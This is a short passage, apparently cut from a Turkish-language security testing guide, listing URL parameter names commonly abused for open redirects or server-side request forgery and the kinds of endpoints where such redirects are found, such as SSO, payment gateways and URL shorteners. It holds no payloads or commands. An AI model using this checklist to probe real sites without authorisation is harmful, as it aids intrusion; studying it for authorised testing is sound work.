next, checkout, checkout_url, continue, return_path, return_url,
forward, path, redir, redirect_uri, view, img_url, image_url, load_url
2. **Yönlendirme Endpoint'lerini Bul**:
- Sosyal giriş entegrasyonları
- Kimlik doğrulama akışları
- Ödeme ağ geçitleri
- "Paylaş" işlevleri
- URL kısaltıcılar
- SSO uygulamaları
- Dosya/kaynak erişim endpoint'leri
